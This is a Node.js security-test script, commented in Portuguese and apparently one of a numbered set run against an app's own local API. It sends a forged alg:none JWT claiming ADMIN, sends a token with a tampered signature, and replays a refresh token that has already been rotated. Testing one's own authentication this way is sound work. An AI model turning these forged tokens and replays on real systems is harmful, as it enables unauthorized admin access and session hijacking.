#!/usr/bin/env node
/**
 * Ataque #9 - JWT fraco (alg: none, adulterado, expirado) e reuso de refresh token (OWASP A07/A04:2025)
 * O que tenta fazer:
 *   1. Envia token forjado com alg: "none" e role: "ADMIN" para GET /auth/me.
 *   2. Envia token com assinatura adulterada e verifica se mensagem interna vaza.
 *   3. Testa rotacao de refresh token e tentativa de reuso do token antigo.
 */
const BASE_URL = process.env.BASE_URL || 'http://localhost:3000/api/v1';

function extractCookie(setCookieHeaders, name) {
  for (const h of setCookieHeaders) {
    if (h.startsWith(`${name}=`)) {
      return h.split(';')[0].slice(name.length + 1);
    }
  }
  return '';
}

async function main() {
  console.log('[1/3] Testando JWT com alg: none...');
  const h = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url');
  const p = Buffer.from(JSON.stringify({ id: 'fake-admin', role: 'ADMIN' })).toString('base64url');
  const algNone = `${h}.${p}.`;
  const rNone = await fetch(`${BASE_URL}/auth/me`, { headers: { Authorization: `Bearer ${algNone}` } });
  console.log(`  alg: none -> HTTP ${rNone.status}`);

  console.log('\n[2/3] Testando JWT com assinatura adulterada...');
  const rTampered = await fetch(`${BASE_URL}/auth/me`, { headers: { Authorization: `Bearer ${h}.${p}.assinatura_falsa` } });
  const jTampered = await rTampered.json();
  console.log(`  adulterado -> HTTP ${rTampered.status} | campo "error" vazado=${Boolean(jTampered.error)}`);

  console.log('\n[3/3] Testando rotacao e deteccao de reuso de refresh token...');
  const uid = `${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const reg = await fetch(`${BASE_URL}/auth/register`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'Teste JWT', email: `jwt_${uid}@itaimvende.local`, password: `StrongPass_${uid}!` }),
  });
  const cookies = reg.headers.getSetCookie ? reg.headers.getSetCookie() : [];
  const oldRefresh = extractCookie(cookies, 'itaim_refresh');
  const csrf = extractCookie(cookies, 'itaim_csrf');
  if (!oldRefresh) {
    console.log('  [AVISO] Servidor nao emitiu cookie itaim_refresh (branch antes?).');
    return;
  }

  // Primeira rotacao (legitima)
  const rot1 = await fetch(`${BASE_URL}/auth/refresh`, {
    method: 'POST',
    headers: {
      Cookie: `itaim_refresh=${oldRefresh}; itaim_csrf=${csrf}`,
      'X-CSRF-Token': csrf,
    },
  });
  console.log(`  1a rotacao (valida) -> HTTP ${rot1.status}`);

  // Reuso do refresh token antigo (ataque de replay)
  const rot2 = await fetch(`${BASE_URL}/auth/refresh`, {
    method: 'POST',
    headers: {
      Cookie: `itaim_refresh=${oldRefresh}; itaim_csrf=${csrf}`,
      'X-CSRF-Token': csrf,
    },
  });
  console.log(`  2a tentativa (reuso do token antigo) -> HTTP ${rot2.status}`);
}

main();
